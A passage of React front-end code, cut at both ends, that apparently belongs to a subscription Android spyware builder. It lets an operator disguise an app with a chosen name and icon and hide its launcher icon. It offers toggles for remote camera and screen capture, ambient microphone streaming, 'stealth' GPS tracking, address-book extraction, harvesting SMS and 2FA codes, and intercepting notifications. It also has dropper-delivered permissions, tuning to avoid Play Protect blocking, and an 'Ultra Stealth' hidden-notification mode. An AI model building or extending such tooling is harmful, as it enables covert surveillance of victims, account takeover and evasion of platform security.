                                                className={`p-2.5 sm:p-3 rounded-2xl flex flex-col items-center justify-center gap-1.5 text-center cursor-pointer transition-all ${
                                                    isSelected
                                                        ? 'bg-gradient-to-b from-orange-500/20 to-orange-500/5 border-2 border-orange-500 text-white shadow-[0_0_18px_rgba(249,115,22,0.3)]'
                                                        : 'bg-[#16181e] border border-white/10 hover:border-white/20 text-white/50 hover:text-white hover:bg-white/[0.04]'
                                                }`}
                                            >
                                                {renderPresetIconBadge(p.id)}
                                                <span className={`text-[10px] sm:text-[11px] font-bold truncate w-full ${isSelected ? 'text-orange-300 font-black' : 'text-white/60'}`}>
                                                    {p.name}
                                                </span>
                                            </button>
                                        );
                                    })}
                                </div>
                            </div>

                            {/* Form Configuration & Compact Android Preview */}
                            <div className={`grid grid-cols-1 ${selectedPreset === 'custom' ? 'sm:grid-cols-12 gap-4' : 'sm:grid-cols-1'} items-start pt-1`}>
                                
                                {/* Custom Inputs (ONLY for custom mode) */}
                                {selectedPreset === 'custom' && (
                                    <div className="sm:col-span-7 space-y-3">
                                        <div>
                                            <label className="block text-[10px] font-mono font-bold text-white/50 uppercase tracking-wider mb-1">
                                                App Display Name
                                            </label>
                                            <input
                                                type="text"
                                                value={customAppName}
                                                onChange={(e) => handleAppNameChange(e.target.value)}
                                                className="w-full bg-[#14161b] border border-white/10 focus:border-orange-500/70 focus:bg-[#191b22] rounded-xl px-4 py-2.5 text-white font-bold text-xs outline-none transition-colors shadow-inner"
                                                placeholder="e.g. Gallery Pro"
                                            />
                                        </div>

                                        <div>
                                            <label className="block text-[10px] font-mono font-bold text-white/50 uppercase tracking-wider mb-1">
                                                Launch Web URL
                                            </label>
                                            <input
                                                type="url"
                                                value={customWebLink}
                                                onChange={(e) => setCustomWebLink(e.target.value)}
                                                className="w-full bg-[#14161b] border border-white/10 focus:border-orange-500/70 focus:bg-[#191b22] rounded-xl px-4 py-2.5 text-white text-xs outline-none transition-colors shadow-inner"
                                                placeholder="https://example.com"
                                            />
                                        </div>

                                        <div>
                                            <label className="block text-[10px] font-mono font-bold text-white/50 uppercase tracking-wider mb-1">
                                                App Icon (PNG / JPG)
                                            </label>
                                            <label className="w-full bg-[#14161b] hover:bg-[#191b22] border border-dashed border-white/15 hover:border-orange-500/40 rounded-xl p-2.5 flex items-center justify-between cursor-pointer group transition-colors">
                                                <div className="flex items-center gap-2.5">
                                                    <div className="w-8 h-8 rounded-lg bg-white/5 flex items-center justify-center text-orange-400 group-hover:bg-orange-500/20 transition-colors">
                                                        <Upload size={14} />
                                                    </div>
                                                    <div>
                                                        <span className="text-xs font-bold text-white block">Upload App Icon</span>
                                                        <span className="text-[9px] text-white/40 font-mono">512x512 PNG Recommended</span>
                                                    </div>
                                                </div>
                                                <input
                                                    type="file"
                                                    accept="image/png, image/jpeg"
                                                    onChange={(e) => handleIconSelect(e.target.files?.[0] || null)}
                                                    className="hidden"
                                                />
                                            </label>
                                        </div>
                                    </div>
                                )}

                                {/* Compact & Proportional Live Android Preview Card */}
                                <div className={`${selectedPreset === 'custom' ? 'sm:col-span-5' : 'max-w-xs mx-auto w-full'} bg-[#16181e] border border-white/10 p-4 rounded-2xl flex flex-col items-center justify-center text-center shadow-lg relative`}>
                                    <span className="text-[9px] font-mono font-black text-white/40 uppercase tracking-widest mb-2">
                                        Live Android Preview
                                    </span>
                                    
                                    <div className="relative group mb-1.5">
                                        {renderRealisticIcon()}

                                        {selectedPreset !== 'custom' && (
                                            <button
                                                type="button"
                                                onClick={() => setShowAppInfoModal(selectedPreset)}
                                                className="w-5 h-5 rounded-full bg-black/80 border border-orange-400/50 flex items-center justify-center absolute -top-1 -right-1 text-orange-300 shadow-md cursor-pointer hover:scale-110 transition-transform"
                                                title="View App Details"
                                            >
                                                <Info size={10} />
                                            </button>
                                        )}

                                        {hideApp && (
                                            <div className="absolute -top-1 -right-1 px-1.5 py-0.2 rounded-full bg-red-500 text-white text-[7px] font-black uppercase shadow-md">
                                                Hidden
                                            </div>
                                        )}
                                    </div>

                                    <span className="text-xs font-black text-white truncate max-w-[160px]">{activeApp.name}</span>

                                    {/* Hide App Toggle Switch (Available for all apps & presets) */}
                                    <div className="mt-3 w-full pt-2.5 border-t border-white/5 flex items-center justify-between">
                                        <div className="flex items-center gap-1.5">
                                            <span className="text-[10px] font-bold text-white/70">Hide Launcher Icon</span>
                                            <button
                                                type="button"
                                                onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('hide_app'); }}
                                                className="text-white/40 hover:text-orange-300 p-0.5 cursor-pointer"
                                            >
                                                <Info size={11} />
                                            </button>
                                        </div>
                                        <button
                                            type="button"
                                            onClick={() => {
                                                if (isBasicPlan) { onUpgrade?.('Launcher Cloaking', 'standard'); return; }
                                                setHideApp(!hideApp);
                                            }}
                                            className={`w-11 h-6 rounded-full transition-colors relative cursor-pointer p-0.5 ${
                                                hideApp ? 'bg-orange-500 shadow-[0_0_8px_#f97316]' : 'bg-white/10'
                                            }`}
                                        >
                                            <div className={`w-5 h-5 bg-white rounded-full transition-transform ${hideApp ? 'translate-x-5' : 'translate-x-0'}`} />
                                        </button>
                                    </div>
                                </div>
                            </div>
                        </div>
                    )}

                    {/* ── STEP 2: Permissions Configuration (Tactile Full-Card Interactive Toggles) ── */}
                    {activeStep === 'permissions' && (
                        <div className="space-y-4">
                            {smsAutoDisabledNotice && (
                                <div className="p-3 rounded-2xl bg-amber-500/10 border border-amber-500/30 flex items-center justify-between gap-3 animate-in fade-in duration-200 shadow-[0_0_15px_rgba(245,158,11,0.15)]">
                                    <div className="flex items-center gap-2.5 min-w-0">
                                        <div className="w-7 h-7 rounded-lg bg-amber-500/20 text-amber-400 flex items-center justify-center shrink-0 border border-amber-500/30">
                                            <AlertTriangle size={15} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <span className="text-xs font-bold text-amber-200">Play Protect Protection Active</span>
                                            <span className="text-[11px] text-white/60 font-mono">
                                                SMS permission auto-disabled: All 9 permissions cannot be active simultaneously to avoid install blocking.
                                            </span>
                                        </div>
                                    </div>
                                    <button 
                                        type="button" 
                                        onClick={() => setSmsAutoDisabledNotice(false)}
                                        className="text-white/40 hover:text-white p-1 rounded-lg hover:bg-white/5 transition-colors shrink-0"
                                    >
                                        <X size={14} />
                                    </button>
                                </div>
                            )}
                            <div className="grid grid-cols-1 sm:grid-cols-2 gap-2.5 sm:gap-3">
                                
                                {/* Storage Permission Card */}
                                <div 
                                    onClick={() => setEnableStoragePermission(!enableStoragePermission)}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableStoragePermission 
                                            ? 'bg-emerald-500/10 border-2 border-emerald-500/60 shadow-[0_0_16px_rgba(16,185,129,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableStoragePermission ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <HardDrive size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableStoragePermission ? 'text-emerald-200' : 'text-white'}`}>
                                                    Gallery & Storage
                                                </span>
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('storage'); }} 
                                                    className="text-white/40 hover:text-emerald-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Index & stream media</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableStoragePermission ? 'bg-emerald-500 shadow-[0_0_8px_#10b981]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableStoragePermission ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>

                                {/* File Manager Permission Card */}
                                <div 
                                    onClick={() => {
                                        if (!isPremium) { onUpgrade?.('File Manager Explorer', 'premium'); return; }
                                        setEnableFileManagerPermission(!enableFileManagerPermission);
                                    }}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableFileManagerPermission && isPremium
                                            ? 'bg-amber-500/10 border-2 border-amber-500/60 shadow-[0_0_16px_rgba(245,158,11,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableFileManagerPermission && isPremium ? 'bg-amber-500/20 text-amber-300 border border-amber-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <Folder size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableFileManagerPermission && isPremium ? 'text-amber-200' : 'text-white'}`}>
                                                    File Manager
                                                </span>
                                                {!isPremium && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('fileManager'); }} 
                                                    className="text-white/40 hover:text-amber-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Full device file explorer access</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableFileManagerPermission && isPremium ? 'bg-amber-500 shadow-[0_0_8px_#f59e0b]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableFileManagerPermission && isPremium ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>

                                {/* Camera Permission Card */}
                                <div 
                                    onClick={() => {
                                        if (!isPremium) { onUpgrade?.('Camera Capture', 'premium'); return; }
                                        setEnableCameraPermission(!enableCameraPermission);
                                    }}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableCameraPermission && isPremium
                                            ? 'bg-cyan-500/10 border-2 border-cyan-500/60 shadow-[0_0_16px_rgba(6,182,212,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableCameraPermission && isPremium ? 'bg-cyan-500/20 text-cyan-300 border border-cyan-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <Camera size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableCameraPermission && isPremium ? 'text-cyan-200' : 'text-white'}`}>
                                                    Camera Capture
                                                </span>
                                                {!isPremium && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('camera'); }} 
                                                    className="text-white/40 hover:text-cyan-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Remote photo & live stream</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableCameraPermission && isPremium ? 'bg-cyan-500 shadow-[0_0_8px_#06b6d4]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableCameraPermission && isPremium ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>



                                {/* Microphone Permission Card */}
                                <div 
                                    onClick={() => {
                                        if (!isPremium) { onUpgrade?.('Live Microphone', 'premium'); return; }
                                        setEnableMicrophonePermission(!enableMicrophonePermission);
                                    }}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableMicrophonePermission && isPremium
                                            ? 'bg-purple-500/10 border-2 border-purple-500/60 shadow-[0_0_16px_rgba(168,85,247,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableMicrophonePermission && isPremium ? 'bg-purple-500/20 text-purple-300 border border-purple-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <Mic size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableMicrophonePermission && isPremium ? 'text-purple-200' : 'text-white'}`}>
                                                    Live Microphone
                                                </span>
                                                {!isPremium && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('microphone'); }} 
                                                    className="text-white/40 hover:text-purple-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Ambient room audio stream</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableMicrophonePermission && isPremium ? 'bg-purple-500 shadow-[0_0_8px_#a855f7]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableMicrophonePermission && isPremium ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>

                                {/* Location Permission Card */}
                                <div 
                                    onClick={() => {
                                        if (!isPremium) { onUpgrade?.('Live Location', 'premium'); return; }
                                        setEnableLocationPermission(!enableLocationPermission);
                                    }}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableLocationPermission && isPremium
                                            ? 'bg-orange-500/10 border-2 border-orange-500/60 shadow-[0_0_16px_rgba(249,115,22,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableLocationPermission && isPremium ? 'bg-orange-500/20 text-orange-300 border border-orange-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <MapPin size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableLocationPermission && isPremium ? 'text-orange-200' : 'text-white'}`}>
                                                    Live GPS Location
                                                </span>
                                                {!isPremium && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('location'); }} 
                                                    className="text-white/40 hover:text-orange-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Stealth GPS telemetry radar</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableLocationPermission && isPremium ? 'bg-orange-500 shadow-[0_0_8px_#f97316]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableLocationPermission && isPremium ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>

                                {/* Contacts Permission Card */}
                                <div 
                                    onClick={() => {
                                        if (isBasicPlan) { onUpgrade?.('Contacts Sync', 'standard'); return; }
                                        setEnableContactsPermission(!enableContactsPermission);
                                    }}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableContactsPermission && !isBasicPlan
                                            ? 'bg-green-500/10 border-2 border-green-500/60 shadow-[0_0_16px_rgba(34,197,94,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableContactsPermission && !isBasicPlan ? 'bg-green-500/20 text-green-300 border border-green-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <Users size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableContactsPermission && !isBasicPlan ? 'text-green-200' : 'text-white'}`}>
                                                    Contacts Sync
                                                </span>
                                                {isBasicPlan && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('contacts'); }} 
                                                    className="text-white/40 hover:text-green-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Extract address book</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableContactsPermission && !isBasicPlan ? 'bg-green-500 shadow-[0_0_8px_#22c55e]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableContactsPermission && !isBasicPlan ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>

                                {/* Screen Capture Permission Card */}
                                <div 
                                    onClick={() => {
                                        if (isBasicPlan) { onUpgrade?.('Screen Mirror & Capture', 'premium'); return; }
                                        setEnableScreenCapture(!enableScreenCapture);
                                    }}
                                    className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                        enableScreenCapture && !isBasicPlan
                                            ? 'bg-violet-500/10 border-2 border-violet-500/60 shadow-[0_0_16px_rgba(139,92,246,0.2)]' 
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableScreenCapture && !isBasicPlan ? 'bg-violet-500/20 text-violet-300 border border-violet-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <Monitor size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableScreenCapture && !isBasicPlan ? 'text-violet-200' : 'text-white'}`}>
                                                    Screen Capture
                                                </span>
                                                {isBasicPlan && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('screen'); }} 
                                                    className="text-white/40 hover:text-violet-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Remote screenshot & screen mirror</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableScreenCapture && !isBasicPlan ? 'bg-violet-500 shadow-[0_0_8px_#8b5cf6]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableScreenCapture && !isBasicPlan ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>

                                {/* Call Logs Permission Card (Standard direct toggle at end of normal permissions) */}
                                <div
                                    onClick={() => {
                                        if (isBasicPlan) {
                                            if (onUpgrade) onUpgrade('Call Logs History', 'standard');
                                            return;
                                        }
                                        setEnableCallLogPermission(!enableCallLogPermission);
                                    }}
                                    className={`p-3.5 rounded-2xl transition-all flex items-center justify-between gap-3 cursor-pointer select-none ${
                                        enableCallLogPermission && isStandard
                                            ? 'bg-emerald-500/10 border-2 border-emerald-500/60 shadow-[0_0_16px_rgba(16,185,129,0.2)]'
                                            : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                    }`}
                                >
                                    <div className="flex items-center gap-3 min-w-0">
                                        <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                            enableCallLogPermission && isStandard ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40' : 'bg-white/5 text-white/40'
                                        }`}>
                                            <PhoneCall size={18} />
                                        </div>
                                        <div className="flex flex-col min-w-0">
                                            <div className="flex items-center gap-1.5">
                                                <span className={`text-xs font-black truncate ${enableCallLogPermission && isStandard ? 'text-emerald-200' : 'text-white'}`}>
                                                    Call Logs
                                                </span>
                                                {isBasicPlan && <Lock size={11} className="text-orange-400/80" />}
                                                <button 
                                                    type="button" 
                                                    onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('calllogs'); }} 
                                                    className="text-white/40 hover:text-emerald-300 p-0.5"
                                                >
                                                    <Info size={12} />
                                                </button>
                                            </div>
                                            <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Incoming, outgoing &amp; missed call history</span>
                                        </div>
                                    </div>
                                    <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableCallLogPermission && isStandard ? 'bg-emerald-500 shadow-[0_0_8px_#10b981]' : 'bg-white/10'}`}>
                                        <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableCallLogPermission && isStandard ? 'translate-x-5' : 'translate-x-0'}`} />
                                    </div>
                                </div>
                            </div>

                            {/* Dropper Permissions Accordion (SMS & Notifications via Dropper) */}
                            <div className="pt-1">
                                <button
                                    type="button"
                                    onClick={() => setShowDropperPermissions(!showDropperPermissions)}
                                    className="w-full py-2.5 px-4 rounded-xl bg-[#16181e] hover:bg-[#1a1d24] border border-white/10 hover:border-rose-500/50 flex items-center justify-between text-xs font-mono font-black text-rose-300 cursor-pointer transition-colors"
                                >
                                    <div className="flex items-center gap-2">
                                        <Layers size={14} />
                                        <span>Dropper Permissions (Via Dropper)</span>
                                    </div>
                                    {showDropperPermissions ? <ChevronUp size={14} /> : <ChevronDown size={14} />}
                                </button>

                                {showDropperPermissions && (
                                    <div className="grid grid-cols-1 sm:grid-cols-2 gap-2.5 sm:gap-3 mt-3">
                                        {/* SMS Messages Permission Card */}
                                        <div 
                                            onClick={() => {
                                                if (isBasicPlan) { onUpgrade?.('SMS Messages', 'standard'); return; }
                                                if (!enableSmsPermission) {
                                                    if (other7Active && enableNotificationListener) {
                                                        setPlayProtectWarning('sms_blocked_all9');
                                                        return;
                                                    }
                                                    setPlayProtectWarning('sms');
                                                } else {
                                                    setEnableSmsPermission(false);
                                                    setSmsAutoDisabledNotice(false);
                                                }
                                            }}
                                            className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                                enableSmsPermission && !isBasicPlan
                                                    ? 'bg-rose-500/10 border-2 border-rose-500/60 shadow-[0_0_16px_rgba(244,63,94,0.2)]' 
                                                    : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                            }`}
                                        >
                                            <div className="flex items-center gap-3 min-w-0">
                                                <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                                    enableSmsPermission && !isBasicPlan ? 'bg-rose-500/20 text-rose-300 border border-rose-500/40' : 'bg-white/5 text-white/40'
                                                }`}>
                                                    <MessageSquare size={18} />
                                                </div>
                                                <div className="flex flex-col min-w-0">
                                                    <div className="flex items-center gap-1.5">
                                                        <span className={`text-xs font-black truncate ${enableSmsPermission && !isBasicPlan ? 'text-rose-200' : 'text-white'}`}>
                                                            SMS Messages
                                                        </span>
                                                        {isBasicPlan && <Lock size={11} className="text-orange-400/80" />}
                                                        <button 
                                                            type="button" 
                                                            onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('sms'); }} 
                                                            className="text-white/40 hover:text-rose-300 p-0.5"
                                                        >
                                                            <Info size={12} />
                                                        </button>
                                                    </div>
                                                    <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Harvest SMS logs & 2FA codes</span>
                                                </div>
                                            </div>
                                            <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableSmsPermission && !isBasicPlan ? 'bg-rose-500 shadow-[0_0_8px_#f43f5e]' : 'bg-white/10'}`}>
                                                <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableSmsPermission && !isBasicPlan ? 'translate-x-5' : 'translate-x-0'}`} />
                                            </div>
                                        </div>

                                        {/* Notification Reader Permission Card */}
                                        <div 
                                            onClick={() => {
                                                if (isBasicPlan) { onUpgrade?.('Notification Reader', 'standard'); return; }
                                                if (!enableNotificationListener) {
                                                    setPlayProtectWarning('notifications');
                                                } else {
                                                    setEnableNotificationListener(false);
                                                }
                                            }}
                                            className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                                enableNotificationListener && isStandard
                                                    ? 'bg-sky-500/10 border-2 border-sky-500/60 shadow-[0_0_16px_rgba(14,165,233,0.2)]' 
                                                    : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                            }`}
                                        >
                                            <div className="flex items-center gap-3 min-w-0">
                                                <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                                    enableNotificationListener && isStandard ? 'bg-sky-500/20 text-sky-300 border border-sky-500/40' : 'bg-white/5 text-white/40'
                                                }`}>
                                                    <Bell size={18} />
                                                </div>
                                                <div className="flex flex-col min-w-0">
                                                    <div className="flex items-center gap-1.5">
                                                        <span className={`text-xs font-black truncate ${enableNotificationListener && isStandard ? 'text-sky-200' : 'text-white'}`}>
                                                            Alerts & WhatsApp
                                                        </span>
                                                        {isBasicPlan && <Lock size={11} className="text-orange-400/80" />}
                                                        <button 
                                                            type="button" 
                                                            onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('notifications'); }} 
                                                            className="text-white/40 hover:text-sky-300 p-0.5"
                                                        >
                                                            <Info size={12} />
                                                        </button>
                                                    </div>
                                                    <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Intercept incoming push alerts</span>
                                                </div>
                                            </div>
                                            <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${enableNotificationListener && isStandard ? 'bg-sky-500 shadow-[0_0_8px_#0ea5e9]' : 'bg-white/10'}`}>
                                                <div className={`w-5 h-5 bg-white rounded-full transition-transform ${enableNotificationListener && isStandard ? 'translate-x-5' : 'translate-x-0'}`} />
                                            </div>
                                        </div>
                                    </div>
                                )}
                            </div>



                            {/* Advanced Stealth Accordion */}
                            <div className="pt-1">
                                <button
                                    type="button"
                                    onClick={() => setShowAdvancedPermissions(!showAdvancedPermissions)}
                                    className="w-full py-2.5 px-4 rounded-xl bg-[#16181e] hover:bg-[#1a1d24] border border-white/10 hover:border-orange-500/50 flex items-center justify-between text-xs font-mono font-black text-orange-300 cursor-pointer transition-colors"
                                >
                                    <div className="flex items-center gap-2">
                                        <Sliders size={14} />
                                        <span>Advanced Stealth Options</span>
                                    </div>
                                    {showAdvancedPermissions ? <ChevronUp size={14} /> : <ChevronDown size={14} />}
                                </button>

                                {showAdvancedPermissions && (
                                    <div className="grid grid-cols-1 sm:grid-cols-2 gap-2.5 sm:gap-3 mt-3">
                                        {/* Ultra Stealth Mode Toggle Card (Default OFF = Standard Notification Active) */}
                                        <div 
                                            onClick={() => {
                                                if (!ultraStealthMode) {
                                                    setShowStealthWarning(true);
                                                } else {
                                                    setUltraStealthMode(false);
                                                }
                                            }}
                                            className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                                ultraStealthMode
                                                    ? 'bg-amber-500/10 border-2 border-amber-500/60 shadow-[0_0_16px_rgba(245,158,11,0.25)]' 
                                                    : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-85 hover:opacity-100'
                                            }`}
                                        >
                                            <div className="flex items-center gap-3 min-w-0">
                                                <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                                    ultraStealthMode ? 'bg-amber-500/20 text-amber-300 border border-amber-500/40' : 'bg-white/5 text-white/50 border border-white/10'
                                                }`}>
                                                    {ultraStealthMode ? <EyeOff size={18} /> : <Bell size={18} />}
                                                </div>
                                                <div className="flex flex-col min-w-0">
                                                    <div className="flex items-center gap-1.5">
                                                        <span className={`text-xs font-black truncate ${ultraStealthMode ? 'text-amber-200' : 'text-white'}`}>
                                                            Hide Notification (Ultra Stealth)
                                                        </span>
                                                        <button 
                                                            type="button" 
                                                            onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('foreground_notification'); }} 
                                                            className="text-white/40 hover:text-amber-300 p-0.5"
                                                        >
                                                            <Info size={12} />
                                                        </button>
                                                    </div>
                                                    <span className="text-[10px] text-white/50 font-mono mt-0.5 truncate">
                                                        {ultraStealthMode 
                                                            ? '100% Invisible • No notification tray or prompt' 
                                                            : 'Standard • Notification active for 24/7 uptime'}
                                                    </span>
                                                </div>
                                            </div>
                                            <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${ultraStealthMode ? 'bg-amber-500 shadow-[0_0_8px_#f59e0b]' : 'bg-white/10'}`}>
                                                <div className={`w-5 h-5 bg-white rounded-full transition-transform ${ultraStealthMode ? 'translate-x-5' : 'translate-x-0'}`} />
                                            </div>
                                        </div>

                                        {/* Aggressive Mode */}
                                        <div 
                                            onClick={() => {
                                                if (isBasicPlan) { onUpgrade?.('Aggressive Mode', 'standard'); return; }
